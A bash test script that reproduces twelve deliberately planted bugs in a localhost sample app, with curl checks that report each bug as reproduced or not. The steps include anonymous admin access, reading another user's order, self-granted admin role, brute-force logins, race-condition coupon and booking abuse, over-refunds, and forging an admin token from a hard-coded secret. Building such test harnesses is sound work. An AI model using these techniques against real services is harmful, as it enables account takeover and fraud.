#!/usr/bin/env bash
# Reproduces the 12 seeded bugs with curl against the local sample app. Localhost only.
# Usage: ./reproduce.sh [port]   (start the app first: python3 app.py --port 8765)
set -u
P="${1:-8765}"; B="http://127.0.0.1:$P"
C(){ curl -s --noproxy '*' --max-time 10 "$@"; }
pass=0; fail=0
ok(){ echo "REPRODUCED $1: $2"; pass=$((pass+1)); }
no(){ echo "NOT REPRODUCED $1: $2"; fail=$((fail+1)); }
C -X POST $B/api/_reset >/dev/null
tok(){ C -X POST $B/api/login -d "{\"name\":\"$1\",\"password\":\"$2\"}" | python3 -c 'import sys,json;print(json.load(sys.stdin).get("token",""))'; }
A=$(tok alice alice-demo-pw)

# SB-01
r=$(C -o /dev/null -w '%{http_code}' $B/api/admin/users); [ "$r" = 200 ] && ok SB-01 "anonymous GET /api/admin/users -> $r" || no SB-01 "$r"
# SB-02
r=$(C -H "Authorization: Bearer $A" $B/api/orders/2); echo "$r" | grep -q '"user_id": 2' && ok SB-02 "alice read order 2 (bob's)" || no SB-02 "$r"
# SB-04
r=$(C -X POST -H "Authorization: Bearer $A" $B/api/orders -d '{}'); echo "$r" | grep -q 'Traceback' && ok SB-04 "traceback + file path leaked" || no SB-04 "$r"
# SB-07
r=$(C -X POST -H "Authorization: Bearer $A" $B/api/orders -d '{"qty":-5}'); echo "$r" | grep -q '"total": -50' && ok SB-07 "qty -5 accepted, total -50" || no SB-07 "$r"
# SB-05
codes=""; for i in $(seq 1 30); do codes="$codes $(C -o /dev/null -w '%{http_code}' -X POST $B/api/login -d '{"name":"alice","password":"wrong"}')"; done
echo "$codes" | grep -q 429 && no SB-05 "got 429" || ok SB-05 "30 bad logins, no 429 (codes: $(echo $codes | tr ' ' '\n' | sort | uniq -c | tr '\n' ' '))"
# SB-06 (coupon has 5; fire 12 in parallel)
C -X POST $B/api/_reset >/dev/null
for i in $(seq 1 12); do C -o /dev/null -w '%{http_code}\n' -X POST -H "Authorization: Bearer $A" $B/api/coupons/redeem & done | sort | uniq -c > /tmp/sb06.$$ ; wait
okc=$(awk '$2==200{print $1}' /tmp/sb06.$$); okc=${okc:-0}
[ "$okc" -gt 5 ] && ok SB-06 "$okc of 12 redeems succeeded, limit was 5" || no SB-06 "only $okc succeeded"; rm -f /tmp/sb06.$$
# SB-03
C -X POST $B/api/_reset >/dev/null
r=$(C -X POST -H "Authorization: Bearer $A" $B/api/profile -d '{"role":"admin"}'); echo "$r" | grep -q '"role": "admin"' && ok SB-03 "alice set her own role to admin" || no SB-03 "$r"
# SB-08: secret is in source; forge a token for uid 3
S=$(grep -o 'JWT_SECRET = "[^"]*"' "$(dirname "$0")/app.py" | cut -d'"' -f2)
F=$(python3 - "$S" <<'PY'
import sys,hmac,hashlib,base64,json
s=sys.argv[1]; b=base64.urlsafe_b64encode(json.dumps({"uid":3,"role":"admin"},separators=(",",":")).encode()).decode().rstrip("=")
print(b+"."+hmac.new(s.encode(),b.encode(),hashlib.sha256).hexdigest())
PY
)
r=$(C -X POST -H "Authorization: Bearer $F" $B/api/profile -d '{"name":"admin"}'); echo "$r" | grep -q '"id": 3' && ok SB-08 "forged admin token with the hard-coded secret accepted" || no SB-08 "$r"
# SB-09: booking split mismatch (commission 8.0 + provider_share 68.0 != subtotal 80.0)
C -X POST $B/api/_reset >/dev/null
r=$(C -X POST -H "Authorization: Bearer $A" $B/api/bookings -d '{"hours":2,"rate":40}')
echo "$r" | grep -q '"provider_share": 68.0' && ok SB-09 "booking split lost 5%: commission 8.0 + share 68.0 != subtotal 80.0" || no SB-09 "$r"
# SB-10: illegal booking state transition completed -> requested
C -X POST -H "Authorization: Bearer $A" $B/api/bookings/1/transition -d '{"status":"completed"}' >/dev/null
r=$(C -X POST -H "Authorization: Bearer $A" $B/api/bookings/1/transition -d '{"status":"requested"}')
echo "$r" | grep -q '"status": "requested"' && ok SB-10 "completed booking reverted to requested" || no SB-10 "$r"
# SB-11: over-refund beyond booking total (90.40)
C -X POST -H "Authorization: Bearer $A" $B/api/bookings/1/refund -d '{"amount":60}' >/dev/null
r=$(C -X POST -H "Authorization: Bearer $A" $B/api/bookings/1/refund -d '{"amount":60}')
echo "$r" | grep -q '"refunded_total": 120.0' && ok SB-11 "two refunds of 60 gave refunded_total 120.0 > total 90.40" || no SB-11 "$r"
# SB-12: double-booking race on same time slot (4 parallel requests all return 201)
C -X POST $B/api/_reset >/dev/null
for i in 1 2 3 4; do C -o /dev/null -w '%{http_code}\n' -X POST -H "Authorization: Bearer $A" $B/api/bookings -d '{"hours":2,"rate":40,"slot":"2026-12-27T10:00"}' & done > /tmp/sb12.$$ ; wait
bkc=$(grep -c '^201$' /tmp/sb12.$$ || true); rm -f /tmp/sb12.$$
[ "$bkc" -gt 1 ] && ok SB-12 "$bkc of 4 parallel bookings succeeded on the same slot" || no SB-12 "only $bkc succeeded"
C -X POST $B/api/_reset >/dev/null
echo "reproduced=$pass not_reproduced=$fail"; [ $fail -eq 0 ]
